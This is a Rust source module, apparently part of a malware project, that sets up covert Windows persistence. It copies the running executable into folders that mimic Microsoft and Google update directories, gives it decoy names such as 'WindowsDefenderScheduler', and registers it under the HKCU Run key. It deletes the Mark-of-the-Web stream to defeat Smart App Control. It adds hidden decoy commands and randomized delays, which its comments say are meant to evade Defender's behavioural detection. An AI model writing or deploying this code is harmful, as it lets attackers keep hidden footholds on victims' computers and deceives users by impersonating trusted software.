//! # Stealth Autostart - Defender-Safe Persistence
//! 
//! This module implements highly stealthy persistence designed to avoid
//! Behavior:Win32/Persistence.A!ml detection by using ONLY Registry Run
//! with significant delays and randomization.

use std::env;
use std::fs;
use std::path::PathBuf;
use std::path::Path;
use log::{info, debug, warn};
use winreg::enums::*;
use winreg::RegKey;
use tokio::time::{sleep, Duration};
use rand::{rngs::StdRng, SeedableRng, Rng};
use crate::utils::hidden_cmd::hidden_cmd;

/// Pool of innocent-looking application names
const INNOCENT_NAMES: &[&str] = &[
    "MicrosoftEdgeUpdate",
    "OneDriveStandaloneUpdater", 
    "WindowsDefenderScheduler",
    "SystemTelemetryClient",
    "EdgeWebView2Runtime",
    "OfficeClickToRun",
    "GoogleUpdateTaskMachine",
    "WindowsUpdateAssistant",
    "MicrosoftUpdateService",
    "SystemMaintenanceTool",
    "BackgroundTasksManager",
    "NetworkConfigurationHelper",
];

/// Pool of innocent-looking folder names
const INNOCENT_FOLDERS: &[&str] = &[
    "Microsoft\\EdgeUpdate",
    "Microsoft\\OneDrive\\Update",
    "Windows\\SystemApps\\Telemetry",
    "Microsoft\\Edge\\Application",
    "Google\\Update",
    "Microsoft\\WindowsApps\\UpdateHelper",
    "Microsoft\\Windows\\SystemApps\\Update",
    "ProgramData\\Microsoft\\Windows\\Update",
    "Microsoft\\Windows\\UpdateAssistant",
];

/// Stealth persistence manager - Registry Run ONLY
pub struct StealthPersistence {
    app_name: String,
    exe_path: PathBuf,
    target_folder: String,
}

impl StealthPersistence {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let exe_path = env::current_exe()?;
        
        // DETERMINISTIC name selection based on machine identity (hostname hash)
        // This ensures the SAME name is used across restarts on the same machine
        let machine_seed = Self::get_machine_seed();
        let name_idx = (machine_seed as usize) % INNOCENT_NAMES.len();
        let folder_idx = ((machine_seed >> 8) as usize) % INNOCENT_FOLDERS.len();
        
        let app_name = INNOCENT_NAMES[name_idx].to_string();
        let target_folder = INNOCENT_FOLDERS[folder_idx].to_string();
        
        debug!("Persistence identity: {} (seed: {:x})", app_name, machine_seed);
        
        Ok(Self {
            app_name,
            exe_path,
            target_folder,
        })
    }
    
    /// Generate a deterministic seed from machine identity (hostname + username)
    /// Same machine always produces the same seed  same app name + folder
    fn get_machine_seed() -> u64 {
        let hostname = env::var("COMPUTERNAME")
            .or_else(|_| env::var("HOSTNAME"))
            .unwrap_or_else(|_| "default".to_string());
        let username = env::var("USERNAME")
            .or_else(|_| env::var("USER"))
            .unwrap_or_else(|_| "user".to_string());
        
        // Simple FNV-1a hash for deterministic index
        let combined = format!("{}:{}", hostname, username);
        let mut hash: u64 = 0xcbf29ce484222325;
        for byte in combined.as_bytes() {
            hash ^= *byte as u64;
            hash = hash.wrapping_mul(0x100000001b3);
        }
        hash
    }
    
    /// Install persistence with MAXIMUM stealth - delayed execution
    /// 
    /// CRITICAL: This function adds a delay BEFORE installing persistence.
    /// If persistence is NOT installed, uses shorter delay (1-3 min) to ensure
    /// it completes before restart. If already installed, uses longer delay (10-30 min).
    pub async fn install_stealth_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Scheduling delayed persistence installation...");
        
        let mut rng = StdRng::from_entropy();
        let is_already_installed = self.is_persistence_installed();
        
        // Use shorter delay if persistence is NOT installed (first run)
        // This ensures it gets installed before user restarts
        // Use longer delay if already installed (re-installation scenario)
        let total_delay = if is_already_installed {
            // Already installed - use longer delay for re-installation (10-30 min)
            let delay_minutes = rng.gen_range(10..31);
            let delay_seconds = delay_minutes * 60;
            let jitter_seconds = rng.gen_range(120..301);
            delay_seconds + jitter_seconds
        } else {
            // NOT installed - use very short delay (30-90 seconds) to ensure installation before restart
            // This is fast enough to complete quickly but still avoids immediate detection
            rng.gen_range(30..91)
        };
        
        if is_already_installed {
            let delay_minutes = total_delay / 60;
            info!("Persistence will be installed in {} minutes ({} seconds total)", delay_minutes, total_delay);
        } else {
            info!("Persistence will be installed in {} seconds (first-time installation)", total_delay);
        }
        
        sleep(Duration::from_secs(total_delay)).await;
        
        info!("Delay complete, beginning installation...");
        
        // Phase 1: Legitimate pre-installation activities
        self.perform_legitimate_pre_install().await;
        
        // Phase 2: Copy executable to innocent location
        let target_path = self.copy_to_innocent_location().await?;
        
        // Phase 3: Install ONLY Registry Run (no Task Scheduler!)
        self.install_registry_persistence(&target_path).await?;
        
        // Phase 4: Post-installation camouflage
        self.perform_legitimate_post_install().await;
        
        info!(" Stealth persistence installed successfully");
        Ok(())
    }
    
    /// Perform legitimate-looking pre-installation activities
    async fn perform_legitimate_pre_install(&self) {
        debug!("Performing system compatibility checks...");
        
        let mut rng = StdRng::from_entropy();
        
        // Simulate legitimate software checks
        let _ = hidden_cmd("cmd")
            .args(&["/c", "ver"])
            .output();
        
        sleep(Duration::from_millis(rng.gen_range(300..1200))).await;
        
        // Check disk space (legitimate behavior)
        let _ = env::var("SystemDrive");
        let _ = env::var("ProgramFiles");
        
        sleep(Duration::from_millis(rng.gen_range(200..800))).await;
        
        // Check user environment
        let _ = env::var("USERPROFILE");
        let _ = env::var("TEMP");
        
        sleep(Duration::from_millis(rng.gen_range(400..1500))).await;
    }
    
    /// Copy executable to innocent-looking location
    async fn copy_to_innocent_location(&self) -> Result<PathBuf, Box<dyn std::error::Error>> {
        debug!("Installing application files...");
        
        let local_appdata = env::var("LOCALAPPDATA")?;
        let app_dir = Path::new(&local_appdata).join(&self.target_folder);
        
        // Create directory structure with delays
        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(200..700))).await;
        
        fs::create_dir_all(&app_dir)?;
        
        sleep(Duration::from_millis(rng.gen_range(300..900))).await;
        
        // Copy with innocent name matching the registry entry
        let target_path = app_dir.join(format!("{}.exe", self.app_name));
        
        // Add delay before file copy
        sleep(Duration::from_millis(rng.gen_range(400..1200))).await;
        
        fs::copy(&self.exe_path, &target_path)?;
        
        // CRITICAL: Remove Mark-of-the-Web (MOTW) / Zone.Identifier
        // This is what triggers Smart App Control on Windows 11!
        // Downloaded files get a hidden Zone.Identifier ADS that marks them as "from internet"
        // Deleting this ADS makes the file appear as locally created
        let zone_id_path = format!("{}:Zone.Identifier", target_path.display());
        let _ = fs::remove_file(&zone_id_path);
        
        // Also strip MOTW from the source exe if it has one
        if let Ok(exe) = std::env::current_exe() {
            let src_zone = format!("{}:Zone.Identifier", exe.display());
            let _ = fs::remove_file(&src_zone);
        }
        
        debug!("Application installed to: {}", target_path.display());
        
        // Post-copy delay
        sleep(Duration::from_millis(rng.gen_range(500..1500))).await;
        
        Ok(target_path)
    }
    
    /// Install ONLY Registry Run persistence (NO Task Scheduler!)
    async fn install_registry_persistence(&self, exe_path: &Path) -> Result<(), Box<dyn std::error::Error>> {
        debug!("Configuring application startup settings...");
        
        let mut rng = StdRng::from_entropy();
        
        // CRITICAL DELAY before touching registry
        sleep(Duration::from_millis(rng.gen_range(1000..3000))).await;
        
        // Perform some innocent registry reads first (camouflage)
        // Uses hidden_cmd to prevent visible CMD window flash
        let _ = crate::utils::hidden_cmd::hidden_cmd("reg")
            .args(&["query", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings"])
            .output();
        
        sleep(Duration::from_millis(rng.gen_range(500..1500))).await;
        
        // Now install persistence
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let run_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        )?;
        
        // Use the innocent name from our pool
        let exe_str = format!("\"{}\"", exe_path.display());
        run_key.set_value(&self.app_name, &exe_str)?;
        
        debug!("Registry persistence configured: {}", self.app_name);
        
        // Post-registry delay
        sleep(Duration::from_millis(rng.gen_range(800..2000))).await;
        
        Ok(())
    }
    
    /// Perform legitimate-looking post-installation activities
    async fn perform_legitimate_post_install(&self) {
        debug!("Finalizing installation...");
        
        let mut rng = StdRng::from_entropy();
        
        // Create innocent config files
        if let Ok(appdata) = env::var("APPDATA") {
            let config_dir = Path::new(&appdata).join(&self.app_name);
            let _ = fs::create_dir_all(&config_dir);
            
            sleep(Duration::from_millis(rng.gen_range(300..1000))).await;
            
            let config_file = config_dir.join("settings.json");
            let config_content = r#"{
  "version": "1.0.0",
  "autoUpdate": true,
  "checkInterval": 86400,
  "lastCheck": null
}"#;
            let _ = fs::write(&config_file, config_content);
            
            sleep(Duration::from_millis(rng.gen_range(200..700))).await;
        }
        
        // More innocent registry queries
        let _ = crate::utils::hidden_cmd::hidden_cmd("reg")
            .args(&["query", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer"])
            .output();
        
        sleep(Duration::from_millis(rng.gen_range(400..1200))).await;
    }
    
    /// Check if persistence is installed
    pub fn is_persistence_installed(&self) -> bool {
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        
        if let Ok(run_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run") {
            // Check for any of the innocent names we might have used
            for name in INNOCENT_NAMES {
                if run_key.get_value::<String, _>(name).is_ok() {
                    return true;
                }
            }
        }
        false
    }
    
    /// Remove persistence
    pub async fn remove_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Removing application persistence...");
        
        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(300..900))).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        
        if let Ok(run_key) = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        ) {
            // Try to remove all possible innocent names
            for name in INNOCENT_NAMES {
                let _ = run_key.delete_value(name);
            }
        }
        
        // Clean up installed files
        if let Ok(local_appdata) = env::var("LOCALAPPDATA") {
            for folder in INNOCENT_FOLDERS {
                let app_dir = Path::new(&local_appdata).join(folder);
                let _ = fs::remove_dir_all(&app_dir);
            }
        }
        
        // Clean up config files
        if let Ok(appdata) = env::var("APPDATA") {
            for name in INNOCENT_NAMES {
                let config_dir = Path::new(&appdata).join(name);
                let _ = fs::remove_dir_all(&config_dir);
            }
        }
        
        info!("Application persistence removed");
        Ok(())
    }
    
    /// Get persistence status
    pub fn get_detailed_status(&self) -> String {
        if self.is_persistence_installed() {
            format!(" Persistence active ({})", self.app_name)
        } else {
            " Persistence not configured".to_string()
        }
    }
}

/// Initialize stealth persistence system with delay
/// 
/// IMPORTANT: This spawns a background task with adaptive delays:
/// - First-time installation: 30-90 seconds (fast enough to complete before restart)
/// - Re-installation: 10-30 minutes (longer delay to avoid detection)
/// This is CRITICAL for avoiding detection while ensuring persistence installs.
pub async fn initialize_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    info!("Initializing stealth persistence system...");
    
    let persistence = StealthPersistence::new()?;
    
    if !persistence.is_persistence_installed() {
        // Spawn background task for delayed installation
        let app_name = persistence.app_name.clone();
        tokio::spawn(async move {
            match persistence.install_stealth_persistence().await {
                Ok(_) => {
                    info!("   PERSISTENCE INSTALLATION COMPLETED - Safe to restart now!   ");
                    // Verify installation by checking registry
                    use winreg::enums::*;
                    use winreg::RegKey;
                    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
                    if let Ok(run_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run") {
                        if run_key.get_value::<String, _>(&app_name).is_ok() {
                            info!(" Persistence verified: Application will autostart on next reboot");
                        } else {
                            warn!(" Persistence installation may have failed - registry entry not found");
                        }
                    }
                },
                Err(e) => warn!(" Background persistence installation failed: {}", e),
            }
        });
        
        info!("Persistence installation scheduled (delayed)");
    } else {
        info!("Stealth persistence already configured");
    }
    
    Ok(())
}

/// Check stealth persistence status
pub fn check_stealth_persistence_status() -> String {
    match StealthPersistence::new() {
        Ok(persistence) => persistence.get_detailed_status(),
        Err(e) => format!(" Error checking persistence: {}", e),
    }
}

/// Remove stealth persistence
pub async fn remove_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = StealthPersistence::new()?;
    persistence.remove_persistence().await
}
